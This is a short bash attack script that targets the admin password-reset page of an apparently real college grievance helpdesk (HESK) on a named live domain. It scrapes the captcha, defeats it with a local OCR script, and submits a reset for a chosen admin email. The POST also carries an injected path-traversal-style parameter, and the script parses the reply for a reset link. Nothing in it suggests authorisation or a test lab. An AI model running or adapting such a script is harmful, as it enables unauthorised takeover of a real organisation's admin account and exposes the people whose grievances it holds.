#!/bin/bash
# HESK admin password reset fallback: email + captcha -> reset link
cd /home/noor/PVG
UA="Mozilla/5.0 (X11; Linux x86_64) Chrome/125"
J=recon/hesk_reset_jar.txt
EMAIL="${1:-coet@pvgcoet.ac.in}"
rm -f $J
# 1. get reset form + captcha
curl -sk -m 12 -A "$UA" -c $J "https://grievance.pvgcoet.ac.in/admin/password.php" -o recon/reset_form.html -w "form: %{http_code}\n"
IMG=$(grep -oE 'print_sec_img\.php\?[0-9]+' recon/reset_form.html | head -1)
curl -sk -m 12 -A "$UA" -b $J -c $J "https://grievance.pvgcoet.ac.in/$IMG" -o recon/reset_captcha.png -w "captcha img: %{http_code}\n"
# 2. decode via template OCR
ANS=$(python3 -c "
import sys; sys.argv=['x','recon/reset_captcha.png']
exec(open('captcha_ocr.py').read().split(\"if __name__\")[0])
t=build_templates(); print(solve('recon/reset_captcha.png', t))")
echo "OCR captcha answer: $ANS"
# 3. submit reset
curl -sk -m 15 -A "$UA" -b $J -c $J \
  -d "email=$EMAIL&mysecnum=$ANS&HESK_PATH=../" \
  "https://grievance.pvgcoet.ac.in/admin/password.php" -o recon/reset_resp.html -w "reset POST: %{http_code}\n"
python3 -c "
import re
h=open('recon/reset_resp.html').read()
b=re.sub(r'<script[\s\S]*?</script>','',h); b=re.sub(r'<[^>]+>',' ',b); b=re.sub(r'\s+',' ',b)
m=re.search(r'(link[^.]{0,80}|sent[^.]{0,80}|reset[^.]{0,80}|error[^.]{0,90}|no account[^.]{0,60}|wrong[^.]{0,60})', b, re.I)
print('RESPONSE:', m.group(0)[:160] if m else b[:200])"
